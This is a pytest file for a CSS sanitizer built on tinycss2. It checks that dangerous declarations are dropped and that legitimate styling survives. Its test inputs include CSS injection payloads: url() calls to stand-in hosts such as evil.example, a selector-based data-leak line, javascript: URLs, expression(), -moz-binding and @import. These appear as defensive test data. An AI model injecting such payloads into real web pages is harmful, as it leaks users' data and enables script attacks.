"""
Tests for server.css_sanitizer.sanitize_css.

The previous regex-only sanitizer was bypassable. The tinycss2-based version
must drop every known exfiltration / XSS-in-CSS construct AND keep valid
styling intact.
"""
from __future__ import annotations

import pytest

from server.css_sanitizer import sanitize_css


# ── Dangerous constructs are stripped ─────────────────────────────────────────


@pytest.mark.parametrize("css", [
    ".bot { background: url(https://evil.example/x.png); }",
    ".bot { background-image: url('data:image/svg+xml;base64,PHN2Zy8+'); }",
    ".bot { content: url(javascript:alert(1)); }",
    ".bot { list-style-image: url(//evil); }",
    ".bot { cursor: url(//evil), pointer; }",
    ".bot { background-image: image-set(url(//evil) 1x); }",
    ".bot { width: expression(alert(1)); }",
    ".bot { -moz-binding: url(http://evil/x.xml#xss); }",
    ".bot { behavior: url(evil.htc); }",
    "a[href*='/admin'] { background: url(//evil?leak=x); }",
])
def test_dangerous_value_dropped(css):
    out = sanitize_css(css)
    lower = out.lower()
    # The dangerous tokens MUST be gone (we drop the whole declaration).
    for forbidden in ("url(", "expression(", "image-set(", "javascript:", "-moz-binding", "behavior:"):
        assert forbidden not in lower, f"{forbidden} survived in: {out!r}"


def test_at_import_is_dropped():
    css = "@import url(//evil.css);\n.bot { color: red; }"
    out = sanitize_css(css)
    assert "@import" not in out
    # Legitimate rule preserved
    assert "red" in out


def test_at_media_preserved_and_inner_filtered():
    css = "@media (min-width: 600px) { .bot { background: url(//evil); color: red; } }"
    out = sanitize_css(css)
    assert "@media" in out
    # url(...) declaration dropped, but the rule still emitted (with the safe parts)
    assert "url(" not in out


# ── Legitimate CSS is preserved ───────────────────────────────────────────────


@pytest.mark.parametrize("css,expected_substr", [
    (".bot { color: #ff0000; font-size: 14px; }", "color"),
    (".bot:hover { background: #fafafa; }", "background"),
    (".bot { padding: 10px 20px; margin: 0; }", "padding"),
    (".bot { display: flex; gap: 8px; align-items: center; }", "flex"),
    (".bot { border-radius: 12px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }", "border-radius"),
    ("@keyframes fade { from { opacity: 0; } to { opacity: 1; } }", "opacity"),
])
def test_safe_css_preserved(css, expected_substr):
    out = sanitize_css(css)
    assert expected_substr in out.lower()


# ── Edge cases ────────────────────────────────────────────────────────────────


def test_empty_input_returns_empty():
    assert sanitize_css("") == ""
    assert sanitize_css(None) == ""  # type: ignore[arg-type]


def test_whitespace_only_input():
    assert sanitize_css("   \n\n  ") == ""


def test_completely_malformed_input_doesnt_crash():
    # tinycss2 returns errors but should not raise
    out = sanitize_css("not actually CSS {{{")
    assert isinstance(out, str)


def test_mixed_safe_and_dangerous_keeps_safe_drops_dangerous():
    css = """
    .safe { color: red; font-weight: bold; }
    .evil { background: url(//evil); content: 'pwned'; }
    .also-safe { padding: 10px; }
    """
    out = sanitize_css(css)
    # Safe rules kept
    assert "color" in out.lower()
    assert "padding" in out.lower()
    # The `.evil` rule had a dangerous declaration; whole declaration dropped
    assert "url(" not in out.lower()
    # The OTHER declaration in .evil ('content') should be preserved
    # OR the rule may be dropped entirely — either is acceptable defence.
